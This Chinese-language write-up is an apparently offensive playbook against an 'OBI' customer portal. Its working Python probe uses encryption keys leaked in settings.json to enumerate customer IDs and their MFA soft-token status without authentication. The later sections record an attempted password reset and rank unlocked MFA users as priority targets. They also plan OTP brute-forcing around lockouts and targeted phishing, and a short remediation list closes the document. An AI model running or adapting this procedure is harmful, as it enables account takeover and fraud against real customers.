# OBI 门户 BFF 未授权账号 / MFA 状态侦察 oracle

> 家族关系（同一 OBI 门户，全部零认证，按需组合）
> - `obi-personas-dni-to-email-unauth-chain`：DNI → id_persona → 邮箱/用户名的完整身份解析链（含 validacion-existencia 字段细节）
> - `obi-personas-filtro-unauth-dni-existence-oracle`：DNI 注册状态 409/200 二分
> - `obi-bundle-hardcoded-test-jwt-unauth-perfilv2-pii`：bundle 内硬编码测试 JWT + perfilV2 PII
> - `biometria-enrolamiento-unauth-idpersona-envelope-oracle`：按 id_persona 读生物识别登记状态
> - `obi-personas-claves-sms-unauth-otp-send`：任意 id_persona + 任意手机号发短信验证码
> - **本条补的是两个新维度：软令牌（MFA）启用/锁定状态，以及服务端安全开关本身。**

## 1. 前置条件

- 目标为 OBI 系客户门户：后端 API 前缀 `/obi/usuarios/api/`，静态资源 `/obi/usuarios/assets/`；
- 公网可达，**无需任何账号 / Cookie / Authorization / API Key**；
- 一个 8 位数字 `id_persona`（内部客户号）：可从 `personas/filtro` 用公开 DNI 换出，或按连号枚举；
- 本机挂代理时必须 `--noproxy '*'`（requests 用 `trust_env=False`），否则拿到代理页造成假 200；
- 依赖：`requests` + `cryptography`（RSA-OAEP-SHA256、AES-CBC）。

## 2. 密钥材料：匿名可读的 settings.json

```bash
curl -sS --noproxy '*' \
  "https://<OBI_HOST>/obi/usuarios/assets/environment-specific-settings/settings.json"
```

返回 200 + JSON，关键字段：

| 字段 | 用途 |
|---|---|
| `publicKey` | RSA 公钥（SPKI，base64 DER），用于构造请求信封 |
| `aesKey` | 16 字节响应解密密钥（base64/明文视版本而定） |
| `prefijoSoftToken` | 软令牌标识符前缀，实测为 `sts_`（**从配置读，别硬编码**） |

这一步本身也是问题：前端静态配置里放了信封密钥与软令牌命名规则，等于把"怎么正确加密请求、怎么解密响应"完整交给匿名访问者。

## 3. 信封格式

- 请求：`data = base64( RSA-OAEP(mgf=MGF1-SHA256, hash=SHA256, label=None) ( plaintext_utf8 ) )`
- 响应：`{"data": "<base64>"}` → `AES-128-CBC`，`key = aesKey 原始字节`，`IV = key`，`PKCS7` 去填充，再 JSON 解析。
- 少数字段（如 `configuraciones/*` 在 `X-Canal` 为 `mobile`/`app`/缺失时）会直接回 AES 信封，代码里对两种形态都兜住。

## 4. 探针脚本

```python
#!/usr/bin/env python3
# OBI BFF 未授权账号 / softToken 状态 oracle（只读，无副作用）
import base64, json, sys, requests
from cryptography.hazmat.primitives import serialization, hashes, padding as sympad
from cryptography.hazmat.primitives.asymmetric import padding as apad
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

HOST = "<OBI_HOST>"
BASE = f"https://{HOST}/obi/usuarios/api"
USR_HEADERS = {"X-Canal": "obi", "X-Aplicacion": "fe-usuarios",
               "Content-Type": "application/json"}
CFG_HEADERS = {"X-Canal": "obi"}

s = requests.Session()
s.trust_env = False          # 不走本机代理

# ---- 0) 取密钥材料 ----
st = s.get(f"https://{HOST}/obi/usuarios/assets/environment-specific-settings/settings.json",
           timeout=15).json()
pub = serialization.load_der_public_key(base64.b64decode(st["publicKey"]))
aes = st["aesKey"].encode()[:16]
prefix = st.get("prefijoSoftToken", "sts_")


def env(plain: str) -> str:
    ct = pub.encrypt(
        plain.encode(),
        apad.OAEP(mgf=apad.MGF1(algorithm=hashes.SHA256()),
                  algorithm=hashes.SHA256(), label=None))
    return base64.b64encode(ct).decode()


def dec(b64: str) -> dict:
    raw = base64.b64decode(b64)
    d = Cipher(algorithms.AES(aes), modes.CBC(aes)).decryptor()
    pt = d.update(raw) + d.finalize()
    u = sympad.PKCS7(128).unpadder()
    return json.loads((u.update(pt) + u.finalize()).decode())


def maybe_envelope(resp):
    """响应可能是明文 JSON，也可能是 {"data": "<AES 信封>"}"""
    try:
        j = resp.json()
    except Exception:
        return None
    if isinstance(j, dict) and set(j.keys()) == {"data"}:
        return dec(j["data"])
    return j


def existencia(idp: int):
    r = s.post(f"{BASE}/usuarios/validacion-existencia/{idp}",
               headers=USR_HEADERS, timeout=15)
    return r.status_code, maybe_envelope(r) or r.text[:200]


def softtoken(idp: int):
    body = json.dumps({"data": env(f"{prefix}{idp}")})
    r = s.post(f"{BASE}/softToken/habilitado",
               headers=USR_HEADERS, data=body, timeout=15)
    if r.status_code != 200:
        return r.status_code, r.text[:200]
    return 200, maybe_envelope(r)


def autogestion():
    r = s.get(f"{BASE}/configuraciones/autogestion",
              headers=CFG_HEADERS, timeout=15)
    return r.status_code, maybe_envelope(r) or r.text[:300]


if __name__ == "__main__":
    for idp in [int(x) for x in sys.argv[1:]]:
        print(f"[{idp}] existencia   ->", existencia(idp))
        print(f"[{idp}] softToken    ->", softtoken(idp))
    print("[config] autogestion ->", autogestion())
```

## 5. 判据速查

| 观察 | 判定 |
|---|---|
| `settings.json` 200 且含 `publicKey`/`aesKey`/`prefijoSoftToken` | 密钥材料未授权泄露，后续信封可离线构造 |
| `validacion-existencia/<id>` → 200 且 `existe:true` | 该 id_persona 是真实客户 |
| `validacion-existencia/<id>` → 404 | 该 id 不存在（与 200 组成存在性 oracle） |
| `softToken/habilitado` → 200，解密得 `{"Identificador":"sts_<id>","Bloqueado":false}` | 该客户已启用软令牌且未锁定，是优先攻击目标 |
| 同上但 `"Bloqueado":true` | 已启用但被锁，先别碰，避免触发/加深锁定 |
| `softToken/habilitado` → 404 `El token no esta habilitado` | 未启用软令牌；也可能 id 根本不存在 → **先用 validacion-existencia 区分** |
| `configuraciones/autogestion` → 200 且 `cambio_clave_habilitado:false`、三因子全 0 | 服务端全局关闭改密，改密类接口的 403 不是"第二因子拦截"，别误判为可绕过 |
| 任意端点回 HTML / SPA 首页 / 502 | 代理或 WAF 介入，判据无效，加 `--noproxy` 重试 |

## 6. 负向佐证：这条 oracle 兑不成改密（本轮结论）

```http
POST /obi/usuarios/api/usuarios/credenciales/resetear-contrasena
{"data": "base64(RSA-OAEP({\"id_persona\":<ID>,\"nueva_clave\":\"...\",\"tipo_mfa\":\"ClaveCanales\",\"clave_canales\":\"0000\"}))"}
```

- 对**真实 id 与不存在 id**、三种 `tipo_mfa`、两个改密接口，响应一律同形：
  `403 372B {"codigo":"CCDH","origen":"UsuarioController","detalle":"Por tu seguridad, el cambio de clave no está disponible en este momento."}`
- 与 `configuraciones/autogestion` 的 `cambio_clave_habilitado=false` + `mensaje_no_disponible` 完全对应：**在 persona 查询与 MFA 校验之前就被全局开关拦下**。
- 结论：web 渠道改密当前不可达（文案指向仅 App 渠道）；本轮没有发生任何凭据变更。下次打同族站要**先读 `configuraciones/autogestion` 再决定要不要花时间在改密链上**。

## 7. 进攻侧价值与延伸（含未验证项）

1. **目标筛选**：`softToken/habilitado` 一次请求即得「是否启用 + 是否锁定」，可批量筛出启用且未锁定的客户，比盲打省掉大量噪声；
2. **标识符可预测**：`identificador = sts_<id_persona>`，不需要任何绑定关系即可构造，`softToken/validacion` 只收 `identificador + token` 两字段，前置条件已被本条补齐；
3. **6 位软令牌空间只有 10^6** —— 但**失败计数、锁定、软令牌有效期本轮未实测**，直接盲跑有把目标锁死的风险；上量前必须先做 3–5 次失败观察计数与锁定文案；
4. **账号画像**：`validacion-existencia` 的 `id_estado_usuario` / `clave_expirada` 可判断口令到期窗口，配合 `perfilV2` 的邮箱做定向钓鱼；
5. 三个探针都是 GET/只读 POST，不改任何服务端状态，可安全做正负对照。

## 8. 失败常见原因

| 现象 | 原因 |
|---|---|
| 全部 400 `data ... invalid` | body 没用 `{"data": base64(...)}` 包一层，或加密用了 PKCS1 而不是 OAEP-SHA256 |
| RSA 报 `Decryption is not available` / 加密端报长度错 | publicKey 未做 base64 DER 解析，或取成了前端另一把 key |
| 200 但解密出乱码 | AES 参数错：应为 128 位、CBC、**IV = key**、PKCS7（不是 GCM、不是零 IV） |
| `softToken/habilitado` 全 404 | 前缀拼错（应取 `prefijoSoftToken`）；或缺 `X-Canal`/`X-Aplicacion` 头 |
| `configuraciones/*` 返回 `{"data": ...}` 解不开 | 该分支无 `X-Canal` 走信封，先按 AesKey 解，不要当明文 |
| 403 CCDH | 不是鉴权问题，是服务端全局关闭；见第 6 节 |
| 全量 id 都返回同样内容 | CDN/WAF 统一改写或被代理污染，先做已知存在/明显不存在的正负对照 |

## 9. 修复建议

1. 上述端点全部接入用户态鉴权，并校验请求的 `id_persona` 与当前会话主体一致；
2. `settings.json` 不要把响应解密密钥与软令牌命名规则下发到匿名可读的静态资源；
3. 软令牌标识符改为服务端随机不可预测值，不要用 `sts_<id_persona>` 这种可推导格式；
4. 存在性类接口统一响应话术与时延，避免 200/404 二分；
5. 对 id_persona 维度做限速、审计与枚举告警；`configuraciones/*` 只对已认证会话返回。